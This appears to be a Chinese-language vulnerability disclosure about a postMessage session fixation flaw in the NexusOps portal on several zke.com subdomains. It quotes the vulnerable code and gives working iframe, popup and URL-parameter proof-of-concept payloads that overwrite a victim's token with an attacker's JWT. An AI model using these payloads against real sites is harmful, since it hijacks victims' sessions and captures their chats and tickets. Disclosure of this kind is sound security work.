# NexusOps 门户：无 origin 校验的 postMessage 会话固定（nexus_portal_token 覆写）

## 1. 组件与数据流

三个子域共用同一套 Vite bundle（如 `mobile-CtYJxHf7.js`）：

- `chat.zke.com` —— 门户聊天，**无 X-Frame-Options / 无 CSP**，可被任意源 iframe。
- `support.zke.com`、`monday.zke.com` —— 工单/客服门户，`x-frame-options: SAMEORIGIN`，iframe 不行，但 `window.open` 弹窗不受影响。

令牌存储：`localStorage.nexus_portal_token` + `sessionStorage.nexus_portal_token`（双写）。
请求侧（axios 拦截器）：读 localStorage 的该值 → `Authorization: Bearer <token>` → 打 `/api/public/config`、`/api/public/tickets` 等。

## 2. 静态证据（判据，30 秒可复核）

监听器（bundle 内 `f6` 组件，偏移约 946887）：只取 `t.data`，**不比较 `event.origin`，也不比较 `event.source`**：

```js
useEffect(()=>{
  const e=t=>{
    const n=t.data;
    if(n.type==="NEXUS_SET_TOKEN"){
      const a=localStorage.getItem("nexus_portal_token"), i=n.token;
      i!==a && ( i ? (localStorage.setItem("nexus_portal_token",i),
                      sessionStorage.setItem("nexus_portal_token",i))
                   : (localStorage.removeItem(...), sessionStorage.removeItem(...)) );
      window.dispatchEvent(new CustomEvent("nexus-portal-auth-changed"))
    }
    // NEXUS_AUTH_SUCCESS 分支：同样双写 storage
  };
  window.addEventListener("message", e)
});
```

同一 bundle 里另有一个 `bi` 监听器**确实**校验 origin —— 说明这是遗漏，不是有意设计。

URL 载体（偏移约 904524）：

```js
const M=new URLSearchParams(window.location.search), z=M.get("token");
z && (localStorage.setItem("nexus_portal_token", z), M.delete("token"), history.replaceState(...))
```

axios（偏移约 210017）：

```js
const t=localStorage.getItem("nexus_portal_token");
t && (e.headers.Authorization="Bearer "+t)
```

响应头矩阵：

| host | status | X-Frame-Options | CSP frame-ancestors |
|---|---|---|---|
| chat.zke.com | 200 | 无 | 无 |
| support.zke.com | 200 | SAMEORIGIN | — |
| monday.zke.com | 200 | SAMEORIGIN | — |

## 3. 前置条件

1. 攻击者持有**任意一个有效门户 customer JWT**。该门户支持邮箱验证码自助登录 `POST /api/public/login`，等价于公开可注册 → 利用门槛极低。
2. 受害者访问攻击者控制的页面（chat 作为 iframe 嵌入，或点击按钮打开 support/monday 弹窗）。
3. 之后受害者继续在该门户聊天 / 提交工单（会话固定后的「收网」）。
4. 标准 Chromium / Firefox，无需插件。

## 4. 复现链路

### A. chat.zke.com —— iframe，零交互

攻击者页面（任意 origin，示例 `http://attacker.test/`）：

```html
<iframe id="f" src="https://chat.zke.com/en_US/chat"></iframe>
<script>
  const JWT = '<攻击者自控有效 JWT>';
  f.onload = () => f.contentWindow.postMessage({type:'NEXUS_SET_TOKEN', token: JWT}, '*');
</script>
```

预期：帧内 `localStorage.nexus_portal_token`、`sessionStorage.nexus_portal_token` 由受害者原值变为 JWT，触发 `nexus-portal-auth-changed`；帧内页面自身随后发出

```http
GET /api/public/config HTTP/2
Host: chat.zke.com
Authorization: Bearer <攻击者 JWT>
```

返回 200 且 `auth_customer` 是**攻击者**账号 → 身份已替换，不只是 storage 被写。

### B. support.zke.com / monday.zke.com —— 弹窗（XFO 只挡 iframe）

```html
<button onclick="w=window.open('https://support.zke.com/')">联系客服</button>
<script>
  // 等弹窗真正落在目标 origin 之后再发，避免消息打在 about:blank 上
  setInterval(() => { try { w.postMessage({type:'NEXUS_SET_TOKEN', token: '<攻击者 JWT>'}, '*'); } catch(e){} }, 500);
</script>
```

预期：弹窗内两个 storage 均被覆写；弹窗内 `GET /api/public/tickets`（带该 Bearer）→ 200 `[]`（攻击者账号视角），`GET /api/public/config` → 200 攻击者 `auth_customer`。
`monday.zke.com` 同理（弹窗会自行跳 `/login`，storage 覆写仍然生效）。

### C. chat 的 `?token=` 载体

```http
GET /en_US/chat?token=CANARY8403URL_xxx HTTP/2
Host: chat.zke.com
```

页面加载后 `localStorage`/`sessionStorage` 立即写入该值，随后 `/api/public/*` 请求带 `Authorization: Bearer CANARY8403URL_xxx`（UI 上地址栏的 `token` 已被 `history.replaceState` 抹掉）。
- `support.zke.com/en_US?token=` → 只写 sessionStorage，axios 只读 localStorage ⇒ 不被消费，**无效**。
- `monday.zke.com/login?token=` → 跳转后 storage 为空，**无效**。

## 5. 有效性对照（避免误判）

| 令牌 | `GET /api/public/tickets` | 结论 |
|---|---|---|
| 随机串 `abc.def.ghi` | 401 | 未登录 |
| 篡改签名 JWT | 401 | 未通过校验 |
| 失效/旧账号 JWT | 403 | 账号已失效 |
| 攻击者自控有效 JWT | 200 | **身份替换成立** |

结论必须用**自控有效 JWT** 得出；用随机串测出的 401 只能证明接口要求鉴权，不能证明利用成立。

## 6. 证伪条件

出现以下任一即本结论不成立：
- 消息处理函数校验 `event.origin` / `event.source`；
- `chat.zke.com` 返回 `X-Frame-Options` 或 CSP `frame-ancestors`，且 support/monday 对弹窗消息也校验来源；
- 注入的 token 不被 axios 采用，或接口仍返回匿名身份。

本次实测三条链路均已动态排除上述情况。

## 7. 影响

受害者后续在门户内的一切行为（聊天内容、工单正文、附件、留资信息）都以攻击者账号身份提交 → 定向信息窃取 + 账号混淆；若门户侧存在基于 session 的客服权限，也可能被用于社工客服人员。

## 8. 产物 / 复现环境（历史记录）

2026-11-18 17:20–17:50Z，Linux + Xvfb :99 + Playwright headful Chromium，`context.route` 注入自控源站 `attacker.test`，经平台记录代理；静态证据取自 live `https://chat.zke.com/assets/mobile-CtYJxHf7.js`。